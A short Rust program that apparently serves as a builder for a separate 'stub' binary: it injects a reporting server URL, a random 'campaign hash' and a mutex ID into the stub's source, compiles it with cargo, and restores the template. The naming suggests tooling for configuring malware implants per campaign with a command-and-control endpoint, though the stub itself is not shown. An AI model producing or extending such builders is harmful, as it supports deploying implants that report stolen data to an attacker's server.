use std::fs;
use std::process::Command;
use uuid::Uuid;

fn main() {
    let server = std::env::args().nth(1).unwrap_or_else(|| "http://127.0.0.1:443/api/report".to_string());
    let campaign_hash = Uuid::new_v4().to_string().replace("-", "")[..16].to_string();
    let mutex = Uuid::new_v4().to_string();

    let template_path = "../stub/src/main.rs";
    let mut code = fs::read_to_string(template_path).expect("Failed to read stub template");

    code = code.replace("{{SERVER}}", &server);
    code = code.replace("{{CAMPAIGN_HASH}}", &campaign_hash);
    code = code.replace("{{MUTEX}}", &mutex);

    fs::write(template_path, &code).expect("Failed to write stub");

    let status = Command::new("cargo")
        .args(["build", "--release", "--manifest-path", "../stub/Cargo.toml"])
        .status()
        .expect("Failed to run cargo build");

    let code_revert = code.replace(&server, "{{SERVER}}")
        .replace(&campaign_hash, "{{CAMPAIGN_HASH}}")
        .replace(&mutex, "{{MUTEX}}");
    fs::write(template_path, code_revert).expect("Failed to revert template");

    if status.success() {
        println!("Built successfully. Hash: {}", campaign_hash);
    } else {
        println!("Build failed");
    }
}
